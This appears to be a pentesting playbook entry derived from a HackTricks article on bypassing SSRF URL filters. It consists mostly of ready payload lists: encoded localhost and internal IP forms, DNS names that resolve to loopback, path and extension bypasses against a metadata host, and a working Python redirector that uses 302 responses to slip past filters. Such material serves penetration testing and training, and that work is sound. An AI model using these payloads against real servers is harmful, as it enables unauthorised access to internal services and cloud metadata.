# URL Format Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53492EAB6D380EDE`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

The Burp extension Burp-Encode-IP implements IP formatting bypasses.

## Concept

The Burp extension Burp-Encode-IP implements IP formatting bypasses.

## Objective

Reproduce the documented solution for URL Format Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Localhost
- Paths and Extensions Bypass
- Bypass via redirect

## Tools

burpsuite, python

## Phases

### analysis: Localhost

The Burp extension Burp-Encode-IP implements IP formatting bypasses.

```bash
# Localhost
http://127.0.0.1:80
http://127.0.0.1:443
http://127.0.0.1:22
http://127.1:80
http://127.000000000000000.1
http://0
http:@0/ --> http://localhost/
http://0.0.0.0:80
http://localhost:80
http://[::]:80/
http://[::]:25/ SMTP
http://[::]:3128/ Squid
http://[0000::1]:80/
http://[0:0:0:0:0:ffff:127.0.0.1]/thefile
http://①②⑦.⓪.⓪.⓪

# CDIR bypass
http://{target_ip}
http://{target_ip}
http://{target_ip}

# Dot bypass
127。0。0。1
127%E3%80%820%E3%80%820%E3%80%821

# Decimal bypass
http://2130706433/ = http://127.0.0.1
http://3232235521/ = http://{target_ip}
http://3232235777/ = http://{target_ip}

# Octal Bypass
http://0177.0000.0000.0001
http://00000177.00000000.00000000.00000001
http://017700000001

# Hexadecimal bypass
127.0.0.1 = 0x7f 00 00 01
http://0x7f000001/ = http://127.0.0.1
http://0xc0a80014/ = http://{target_ip}
0x7f.0x00.0x00.0x01
0x0000007f.0x00000000.0x00000000.0x00000001

# Add 0s bypass
127.000000000000.1

# You can also mix different encoding formats
# https://www.silisoftware.com/tools/ipconverter.php

# Malformed and rare
localhost:+11211aaa
localhost:00011211aaaa
http://0/
http://127.1
http://127.0.1

# DNS to localhost
localtest.me = 127.0.0.1
customer1.app.localhost.my.company.127.0.0.1.nip.io = 127.0.0.1
mail.ebc.apple.com = {target_ip} (localhost)
127.0.0.1.nip.io = 127.0.0.1 (Resolves to the given IP)
www.example.com.customlookup.www.google.com.endcustom.sentinel.pentesting.us = Resolves to www.google.com
http://customer1.app.localhost.my.company.127.0.0.1.nip.io
http://bugbounty.dod.network = {target_ip} (localhost)
1ynrnhl.xip.io == {target_ip}
spoofed.burpcollaborator.net = 127.0.0.1
```

### exploitation: Paths and Extensions Bypass

If you are required that the URL must end in a path or an extension, or must contain a path you can try one of the following bypasses:

**Expected:** https://metadata/vulerable/path#/expected/path
https://metadata/vulerable/path#.extension
https://metadata/expected/path/..%2f..%2f/vulnerable/path

### exploitation: Bypass via redirect

It might be possible that the server is filtering the original request of a SSRF but not a possible redirect response to that request.\ For example, a server vulnerable to SSRF via: url=https://www.google.com/ might be filtering the url param. But if you uses a python server to respond with a 302 to the place where you want to redirect, you might be able to access filtered IP addresses like 127.0.0.1 or even filtered protocols like gopher.\ Check out this report.

```python
#!/usr/bin/env python3

#python3 ./redirector.py 8000 http://127.0.0.1/

import sys
from http.server import HTTPServer, BaseHTTPRequestHandler

if len(sys.argv)-1 != 2:
    print("Usage: {}  ".format(sys.argv[0]))
    sys.exit()

class Redirect(BaseHTTPRequestHandler):
   def do_GET(self):
       self.send_response(302)
       self.send_header('Location', sys.argv[2])
       self.end_headers()

HTTPServer(("", int(sys.argv[1])), Redirect).serve_forever()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
